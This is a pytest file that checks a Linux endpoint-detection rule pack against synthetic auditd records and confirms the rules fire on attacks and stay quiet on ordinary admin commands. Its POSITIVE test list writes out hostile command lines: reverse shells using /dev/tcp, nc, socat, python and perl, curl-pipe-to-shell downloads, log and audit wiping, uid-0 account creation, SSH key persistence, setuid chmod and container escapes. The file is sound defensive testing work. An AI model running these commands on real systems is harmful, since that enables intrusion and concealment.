"""Phase 3d: the Linux EDR rule pack (backend/rulepacks/kavach-edr-linux.json, docs/edr-detection-pack.md).

Every case is a SYNTHETIC audit record written in the documented auditd format, run through the real chain: the agent's auditd reader -> the server's real schema and processor -> the stored `events`
row -> the real custom-rule engine. Nothing here is real attacker activity, and nothing is a recording from a real host: this shows that the rules match the strings they were written for and stay
quiet on the ordinary commands listed below. It does NOT measure false positives on a real fleet; that needs the preview on stored events (docs/edr-detection-pack.md)."""
import json
import os
import re
import sys
import time

import pytest

HERE = os.path.dirname(os.path.abspath(__file__))
BACKEND = os.path.abspath(os.path.join(HERE, ".."))
sys.path.insert(0, HERE)
sys.path.insert(0, os.path.join(BACKEND, "services", "processor"))
import custom_rules as C  # noqa: E402
from test_agent_auditd import A, connect_event, exec_event, users, write  # noqa: E402,F401
from test_process_telemetry import handle, processor, rows  # noqa: E402,F401

PACK = os.path.join(BACKEND, "rulepacks", "kavach-edr-linux.json")
MITRE = json.load(open(os.path.join(BACKEND, "ruleset", "mitre_map.json")))
BUNDLE = json.load(open(PACK))
RULES = {}                                                       # "edr-lin-001" -> CustomRule
for item in BUNDLE["rules"]:
    gid = next(g for g in item["rule"]["groups"] if g.startswith("edr-lin-"))
    RULES[gid] = C.CustomRule(item["rule"], MITRE)

# what the auditd reader can fill in (docs/agent-auditd.md). A rule that tests anything else would silently never match on a host that only has auditd.
AUDITD_FIELDS = {"user", "asset_id", "dst_ip", "src_ip", "process", "hostname", "message", "data.action", "data.name", "data.exe", "data.cmdline", "data.cwd", "data.user", "data.uid", "data.auid",
                 "data.login_user", "data.pid", "data.ppid", "data.tty", "data.session", "data.direction", "data.dst_port", "data.dst_ip", "data.src_ip", "data.src_port"}


# ------------------------------------------------------------------ the pack as a file
def test_the_bundle_is_a_valid_import_file_and_every_rule_compiles_without_errors_or_warnings():
    assert BUNDLE["format"] == "kavach-custom-rules/1" and len(RULES) == len(BUNDLE["rules"]) >= 25
    for gid, r in RULES.items():
        assert not r.errors and not r.warnings, (gid, r.errors, r.warnings)


def test_every_rule_is_attack_mapped_explained_and_grouped():
    names = set()
    for gid, r in RULES.items():
        assert r.mitre and all(t in MITRE for t in r.mitre), gid
        assert "kavach-edr-pack" in r.groups and r.description and r.recommendation, gid
        assert len(r.description) > 40 and len(r.recommendation) > 20, gid
        assert set(r.families) <= {"process", "network.connection"}, gid
        assert 1 <= r.severity <= 13, gid
        assert r.name not in names, "duplicate name " + r.name
        names.add(r.name)
    assert len({tuple(sorted(r.groups)) for r in RULES.values()}) == len(RULES)


def test_a_rule_names_no_response_and_no_command_to_run():
    """a rule is only a detection: its text may not tell the reader to run anything for them, and the file carries no action key (the schema refuses unknown keys, checked below)"""
    for item in BUNDLE["rules"]:
        assert set(item["rule"]) <= {"format", "name", "description", "severity", "families", "match", "exclude", "threshold", "mitre", "groups", "recommendation"}
        assert not re.search(r"\b(kill|rm -rf|iptables)\b", item["rule"]["recommendation"].lower()), item["rule"]["name"]


def test_rules_only_use_fields_the_auditd_reader_really_fills():
    def fields(r):
        out = {c.field for c in r.all + r.any}
        for g in r.exclude:
            out |= {c.field for c in g}
        if r.threshold:
            out |= set(r.threshold["group_by"])
        return out
    for gid, r in RULES.items():
        bad = fields(r) - AUDITD_FIELDS
        assert not bad, "%s uses %s, which an auditd host does not report (parent_*, sha256, guids ... need another sensor)" % (gid, sorted(bad))


def test_every_process_rule_looks_at_starts_only():
    """an end record (include_exit) repeats the command line: without this a rule would alert twice"""
    for gid, r in RULES.items():
        if r.families == ["process"]:
            assert any(c.field == "data.action" and c.op == "equals" and c.value == "start" for c in r.all), gid


def test_every_regular_expression_is_cheap_on_hostile_input():
    hostile = ["a" * 4000, "/dev/tcp/" + "x" * 3900, "curl " + " " * 3900, "-" * 3000 + "sudo", ("curl a|" * 400)]
    for gid, r in RULES.items():
        for c in r.all + r.any + [x for g in r.exclude for x in g]:
            if c.op == "regex":
                for h in hostile:
                    t = time.time()
                    c.rx.search(h[:C.MAX_MATCH_TEXT])
                    assert time.time() - t < 0.2, (gid, c.value)


def test_the_console_validator_accepts_the_whole_pack():
    """the console validates an import with services/processor/rules_cli.validate: use that very code"""
    import rules_cli
    res = rules_cli.validate({"kind": "custom_batch", "items": [json.dumps(i["rule"]) for i in BUNDLE["rules"]]})
    assert [r["status"] for r in res["results"]] == ["supported"] * len(BUNDLE["rules"]) and all(r["ok"] and not r["warnings"] for r in res["results"])


# ------------------------------------------------------------------ the cases
def X(args, exe=None, euid=1001, auid=1001, cwd="/home/alice"):
    return ("x", args, exe or ("/usr/bin/" + args[0].rsplit("/", 1)[-1]), euid, auid, cwd)


def N(ip="203.0.113.9", port=443, exe="/usr/bin/curl", auid=1001):
    return ("n", ip, port, exe, auid)


UNSET = A.AUDIT_UNSET
SH = ["bash", "-c"]
# (label, step, the rules that must fire: a set of "edr-lin-NNN")
POSITIVE = [
    ("reverse shell /dev/tcp", X(SH + ["bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"], "/bin/bash"), {"001"}),
    ("nc -e", X(["nc", "-e", "/bin/sh", "203.0.113.9", "4444"]), {"002"}),
    ("ncat --exec", X(["ncat", "203.0.113.9", "4444", "--exec", "/bin/bash"]), {"002"}),
    ("socat exec", X(["socat", "exec:bash -li,pty,stderr,setsid,sigint,sane", "tcp:203.0.113.9:4444"]), {"003"}),
    ("python socket shell", X(["python3", "-c", "import socket,subprocess,os;s=socket.socket();s.connect(('203.0.113.9',4444));subprocess.call(['/bin/sh','-i'])"]), {"004"}),
    ("perl socket shell", X(["perl", "-e", "use Socket;socket(S,PF_INET,SOCK_STREAM,0);exec('/bin/sh -i');"]), {"004"}),
    ("curl | sh", X(SH + ["curl -s http://203.0.113.9/x.sh | sh"], "/bin/bash"), {"005"}),
    ("wget -qO- | sudo bash", X(["sh", "-c", "wget -qO- http://203.0.113.9/i | sudo bash"], "/bin/sh"), {"005"}),
    ("base64 -d | sh", X(SH + ["echo aWQ= | base64 -d | sh"], "/bin/bash"), {"006"}),
    ("run from /tmp", X(["/tmp/.x/payload"], "/tmp/.x/payload"), {"007"}),
    ("run from /dev/shm", X(["./a"], "/dev/shm/a", cwd="/dev/shm"), {"007"}),
    ("curl -o /tmp", X(["curl", "-o", "/tmp/x", "http://203.0.113.9/x"]), {"008"}),
    ("history -c", X(SH + ["history -c"], "/bin/bash"), {"009"}),
    ("unset HISTFILE", X(SH + ["unset HISTFILE; ls"], "/bin/bash"), {"009"}),
    ("rm a system log", X(["rm", "-f", "/var/log/auth.log"]), {"010"}),
    ("shred the history", X(["shred", "-u", "/home/alice/.bash_history"]), {"010"}),
    ("auditctl -e 0", X(["auditctl", "-e", "0"], "/usr/sbin/auditctl", euid=0), {"011"}),
    ("auditctl -D by full path", X(["/usr/sbin/auditctl", "-D"], "/usr/sbin/auditctl", euid=0), {"011"}),
    ("setenforce 0", X(["setenforce", "0"], "/usr/sbin/setenforce", euid=0), {"011"}),
    ("stop auditd", X(["systemctl", "stop", "auditd"], "/usr/bin/systemctl", euid=0), {"012"}),
    ("mask rsyslog", X(["systemctl", "mask", "rsyslog.service"], "/usr/bin/systemctl", euid=0), {"012"}),
    ("useradd by a person", X(["useradd", "-m", "bob"], "/usr/sbin/useradd", euid=0), {"013"}),
    ("usermod -aG sudo", X(["usermod", "-aG", "sudo", "bob"], "/usr/sbin/usermod", euid=0), {"014"}),
    ("gpasswd -a bob wheel", X(["gpasswd", "-a", "bob", "wheel"], "/usr/bin/gpasswd", euid=0), {"014"}),
    ("second uid 0 account", X(["useradd", "-o", "-u", "0", "toor"], "/usr/sbin/useradd", euid=0), {"013", "014"}),
    ("authorized_keys append", X(SH + ["echo ssh-rsa AAAAB3Nza >> /home/bob/.ssh/authorized_keys"], "/bin/bash"), {"015"}),
    ("chmod u+s", X(["chmod", "u+s", "/tmp/sh"]), {"016"}),
    ("chmod 4755", X(["chmod", "4755", "/usr/local/bin/x"]), {"016"}),
    ("cat /etc/shadow", X(["cat", "/etc/shadow"], euid=0), {"017"}),
    ("web account shell", X(["sh", "-c", "id"], "/bin/sh", euid=33, auid=UNSET), {"019"}),
    ("nmap", X(["nmap", "-sS", "10.0.0.0/24"]), {"020"}),
    ("hydra", X(["hydra", "-l", "root", "-P", "list.txt", "ssh://10.0.0.5"]), {"020"}),
    ("chisel", X(["chisel", "client", "203.0.113.9:8080", "R:socks"], "/opt/t/chisel"), {"021"}),
    ("miner command line", X(["./kworker", "-o", "stratum+tcp://pool.example.net:3333", "-u", "wallet"], "/opt/m/kworker"), {"022"}),
    ("miner option", X(["./a", "--donate-level", "1"], "/opt/m/a"), {"022"}),
    ("nsenter into pid 1", X(["nsenter", "-t", "1", "-m", "-u", "-i", "-n", "sh"], "/usr/bin/nsenter", euid=0), {"023"}),
    ("kernel module by a person", X(["insmod", "/tmp/r.ko"], "/usr/sbin/insmod", euid=0), {"024"}),
    ("LD_PRELOAD", X(SH + ["LD_PRELOAD=/tmp/x.so ls"], "/bin/bash"), {"025"}),
    ("ld.so.preload", X(["sh", "-c", "echo /tmp/x.so > /etc/ld.so.preload"], "/bin/sh", euid=0), {"025"}),
    ("privileged container with host mounted", X(["docker", "run", "--rm", "--privileged", "-v", "/:/host", "alpine", "chroot", "/host"], "/usr/bin/docker"), {"029"}),
    ("docker socket mounted", X(["docker", "run", "-v", "/var/run/docker.sock:/var/run/docker.sock", "--privileged", "alpine"], "/usr/bin/docker"), {"029"}),
    ("shell connects out", N(exe="/bin/bash", port=4444), {"026", "028"}),
    ("tmp binary connects out", N(exe="/tmp/payload", port=443), {"027"}),
    ("mining port", N(exe="/usr/bin/curl", port=3333), {"028"}),
]

# ordinary activity that must not alert. Not a measure of a real fleet: see the module docstring.
BENIGN = [
    X(["apt-get", "update"], euid=0), X(["systemctl", "restart", "nginx"], "/usr/bin/systemctl", euid=0), X(["systemctl", "status", "auditd"], "/usr/bin/systemctl", euid=0),
    X(["ls", "-la", "/tmp"]), X(["git", "pull"]), X(["ssh", "bob@db01"]), X(["docker", "ps"]), X(["docker", "run", "-d", "-p", "80:80", "nginx"]),
    X(["python3", "/opt/app/run.py"]), X(["cat", "/etc/passwd"]), X(["cat", "/var/log/syslog"]), X(["tail", "-f", "/var/log/auth.log"]),
    X(["chmod", "+x", "deploy.sh"]), X(["chmod", "755", "/usr/local/bin/x"]), X(["chmod", "644", "notes.txt"]), X(["chmod", "1777", "/srv/share"]), X(["rm", "-rf", "/tmp/build"]),
    X(["curl", "-fsSL", "https://example.com/api", "-o", "out.json"]), X(["curl", "-s", "https://example.com/health"]), X(["logrotate", "/etc/logrotate.conf"], euid=0, auid=UNSET),
    X(["useradd", "-m", "svc-app"], "/usr/sbin/useradd", euid=0, auid=UNSET),                      # a provisioning tool: no login session
    X(["modprobe", "overlay"], "/usr/sbin/modprobe", euid=0, auid=UNSET),                          # the system at boot: no login session
    X(["usermod", "-aG", "docker", "bob"], "/usr/sbin/usermod", euid=0), X(["sudo", "-l"]), X(SH + ["echo hello"], "/bin/bash"), X(["sh", "-c", "date"], "/bin/sh"), X(["crontab", "-l"]),
    X(["nginx", "-t"], euid=33, auid=UNSET), X(["php-fpm8.2"], "/usr/sbin/php-fpm8.2", euid=33, auid=UNSET), X(["sh", "-c", "/usr/sbin/sendmail -t -i"], "/bin/sh", euid=33, auid=UNSET),
    X(["auditctl", "-l"], "/usr/sbin/auditctl", euid=0), X(["auditctl", "-s"], "/usr/sbin/auditctl", euid=0), X(["systemctl", "stop", "nginx"], "/usr/bin/systemctl", euid=0),
    X(["tee", "/home/alice/notes.txt"]), X(["cat", "/home/alice/.ssh/authorized_keys"]), X(["nsenter", "--help"], euid=0), X(["whoami"]), X(["uname", "-a"]),
    X(["python3", "-m", "http.server"]), X(["perl", "-e", "print 1"]), X(["bash", "-c", "ls /var/log"], "/bin/bash"), X(["curl", "-o", "/home/alice/x.tgz", "https://example.com/x.tgz"]),
    X(["grep", "-r", "password", "/home/alice/docs"]), X(["grep", "-r", "/dev/tcp/", "/var/www"]), X(["ssh-copy-id", "bob@db01"]), X(["sh", "-c", "cat ~/.ssh/id_rsa.pub >> ~/.ssh/authorized_keys"], "/bin/sh"),
    N(exe="/usr/bin/curl", port=443), N(exe="/usr/bin/ssh", port=22), N(exe="/usr/bin/apt-get", ip="198.51.100.20", port=80), N(exe="/usr/bin/python3", port=8443),
]
# the one case above that looks benign and still fires: documented, so it is not hidden (the pack warns about it)
KNOWN_NOISY = {"ssh-copy-id style append of the user's own key": {"015"}}


@pytest.fixture(scope="module")
def chain(tmp_path_factory):
    return build_chain(tmp_path_factory.mktemp("edrpack"))


def build_chain(tmp):
    """every case as audit records -> real agent -> real schema + processor -> stored events rows. Returns {case index: [events rows]} (also used by edr_pack_live.py)"""
    mp = pytest.MonkeyPatch()
    cfg = A.platform_defaults("Linux")
    cfg["state_dir"] = str(tmp / "state")
    os.makedirs(cfg["state_dir"])
    cfg["spool"]["max_events_per_batch"] = 100000
    c = cfg["collectors"]["auditd"]
    c.update(enabled=True, path=str(tmp / "audit.log"), keys=[], interval_s=0)
    mp.setattr(A, "_owner", users)
    ag = A.Agent(cfg, {"agent_id": "ag-test-0001", "key": "k"}, None)
    ag.cycle_cfg = ag._auditd_setup(c)
    ag.cycle_cfg["from_beginning"] = True
    ag.state = {"off": {}, "asm": A.AuditAssembler(3.0), "counters": {}, "emitted": 0}
    allc = [(f"+{i}", s) for i, (_, s, _) in enumerate(POSITIVE)] + [(f"-{i}", s) for i, s in enumerate(BENIGN)]
    lines = []
    for n, (tag, step) in enumerate(allc):
        pid, serial = 20000 + n, 100 + n
        if step[0] == "x":
            _, args, exe, euid, auid, cwd = step
            lines += exec_event(serial, args, pid=pid, exe=exe, euid=euid, auid=auid, ms=100 + n % 800, cwd=cwd, tty="pts0" if auid != UNSET else "(none)", ses="3" if auid != UNSET else "4294967295")
        else:
            _, ip, port, exe, auid = step
            lines += connect_event(serial, ip=ip, port=port, pid=pid, exe=exe, euid=auid, auid=auid, ms=100 + n % 800)
    write(ag.cycle_cfg["path"], lines, "w")
    ag.auditd_cycle(ag.state, ag.cycle_cfg, time.time())
    assert len(ag.buf) == len(allc), "every synthetic record became exactly one event"
    # build the processor like the other suites do (its fixture is function scoped, so do it by hand)
    import types
    saved = {n: sys.modules.pop(n) for n in ("app", "main") if n in sys.modules}
    k = types.ModuleType("siemcommon.kafkautil")
    k.dumps, k.make_consumer, k.make_producer, k.wait_for_kafka = json.dumps, None, None, None
    mp.setitem(sys.modules, "siemcommon.kafkautil", k)
    mp.setenv("CH_PROCESSOR_PASSWORD", "unused-password")
    mp.setenv("WAZUH_RULESET_DIR", os.path.join(BACKEND, "ruleset"))
    mp.setenv("SCHEMA_DIR", os.path.join(BACKEND, "schemas"))
    from siemcommon import schema
    mp.setattr(schema, "SCHEMA_DIR", os.path.join(BACKEND, "schemas"))
    mp.setattr(schema, "_validator", None)
    saved_path = list(sys.path)
    sys.path.insert(0, os.path.join(BACKEND, "services", "processor"))
    import main
    sys.path[:] = saved_path
    p = main.Processor()
    by_pid = {}
    for w in [json.loads(json.dumps(e)) for e in ag.buf]:
        _, out = handle(main, w, p)
        for r in rows(out, "events"):
            by_pid.setdefault(r["pid"] if "pid" in r else json.loads(r["data"])["pid"], []).append(r)
    for n in ("app", "main"):
        sys.modules.pop(n, None)
    sys.modules.update(saved)
    mp.undo()
    return {i: by_pid.get(20000 + i, []) for i in range(len(allc))}


def fired(events):
    """rules that ALERT on these events. A threshold rule matches every counted event but alerts only at its count: it has its own test below"""
    return {gid[-3:] for e in events for gid, r in RULES.items() if not r.threshold and r.applies(e) and r.quick(e)}


def test_every_positive_case_fires_exactly_the_rules_written_for_it(chain):
    problems = []
    for i, (label, _, want) in enumerate(POSITIVE):
        ev = chain[i]
        got = fired(ev)
        if len(ev) != 1 or got != want:
            problems.append((label, "events=%d" % len(ev), "want", sorted(want), "got", sorted(got)))
    assert not problems, "\n".join(map(str, problems))


def test_ordinary_commands_raise_nothing_except_what_the_pack_documents(chain):
    base = len(POSITIVE)
    noisy = []
    for i, step in enumerate(BENIGN):
        ev = chain[base + i]
        assert len(ev) == 1
        got = fired(ev[:1])
        if got:
            noisy.append((step[1] if step[0] == "x" else step[1:], sorted(got)))
    # the one append of the user's OWN key through a shell is by design indistinguishable from an attacker's: rule 015 says so (medium confidence, preview first)
    assert noisy == [(["sh", "-c", "cat ~/.ssh/id_rsa.pub >> ~/.ssh/authorized_keys"], ["015"])], noisy


def test_each_rule_has_at_least_one_positive_case():
    covered = {"edr-lin-" + g for _, _, want in POSITIVE for g in want} | {"edr-lin-018"}            # 018 is a threshold rule: tested below
    assert set(RULES) == covered, sorted(set(RULES) ^ covered)


# ------------------------------------------------------------------ the one threshold rule
def _recon(chain_rows, n_commands, login=True, spread=1):
    r = RULES["edr-lin-018"]
    th = C.Threshold()
    fires = []
    for i in range(n_commands):
        ev = dict(chain_rows[0])
        ev["event_id"] = "e%d" % i
        data = json.loads(ev["data"])
        data.update(name=["whoami", "id", "uname", "hostname", "ifconfig", "netstat", "arp", "w", "who", "last"][i % 10], action="start")
        if not login:
            data.pop("login_user", None)
        ev["data"] = json.dumps(data)
        ev["_data"] = None
        ev.pop("_data")
        if r.applies(ev) and r.quick(ev):
            f = th.hit(r, ev, 1000 + i * spread)
            if f:
                fires.append(f)
    return fires


def test_recon_burst_fires_on_the_eighth_command_within_two_minutes_per_host_and_user(chain):
    base = chain[0]
    assert len(_recon(base, 7, spread=5)) == 0
    f = _recon(base, 8, spread=5)
    assert len(f) == 1 and f[0]["count"] == 8 and f[0]["group"]["data.login_user"] == "alice"
    assert _recon(base, 8, spread=30) == [], "eight commands over four minutes is not a burst"
    assert _recon(base, 30, login=False) == [], "services and cron have no login session and are never counted"


# ------------------------------------------------------------------ the pack through the engine's own paths
def test_each_positive_case_explains_itself_with_the_values_it_matched(chain):
    for i, (label, _, want) in enumerate(POSITIVE):
        e = chain[i][0]
        for g in want:
            ex = RULES["edr-lin-" + g].explain(e)
            assert ex["matched"] and ex["excluded_by"] is None and all(c["passed"] for c in ex["conditions"] if c["clause"] == "all"), (label, g)
            assert any(c["actual"] for c in ex["conditions"]), "the alert shows the real value that matched: " + label


def test_a_shell_connection_to_the_machine_itself_is_not_flagged_even_if_a_sensor_reports_it(chain):
    """the auditd reader already drops loopback; another sensor may not, so the rules carry their own exclusion"""
    e = dict(chain[POSITIVE.index(next(p for p in POSITIVE if p[0] == "shell connects out"))][0])
    for ip in ("127.0.0.1", "::1"):
        local = dict(e, dst_ip=ip)
        assert not RULES["edr-lin-026"].quick(local) and not RULES["edr-lin-028"].quick(local)
    assert RULES["edr-lin-026"].quick(dict(e, dst_ip="10.1.2.3")), "an internal address is still flagged: a pivot is as interesting as an internet address"


# ------------------------------------------------------------------ importing it
def test_every_rule_has_a_stable_id_so_a_second_import_is_skipped_not_duplicated():
    uids = [i["uid"] for i in BUNDLE["rules"]]
    assert all(re.match(r"^custom:[0-9a-f]{8}$", u) for u in uids) and len(set(uids)) == len(uids)
    for i in BUNDLE["rules"]:
        gid = next(g for g in i["rule"]["groups"] if g.startswith("edr-lin-"))
        import hashlib
        assert i["uid"] == "custom:" + hashlib.sha256(("kavach-edr-linux/" + gid).encode()).hexdigest()[:8], "ids are derived from the rule number: never reshuffled"


def test_the_file_fits_the_importers_limits():
    assert os.path.getsize(PACK) < 512 * 1024 and len(BUNDLE["rules"]) <= 500 and all(i["folder"] == "EDR pack (Linux)" for i in BUNDLE["rules"])
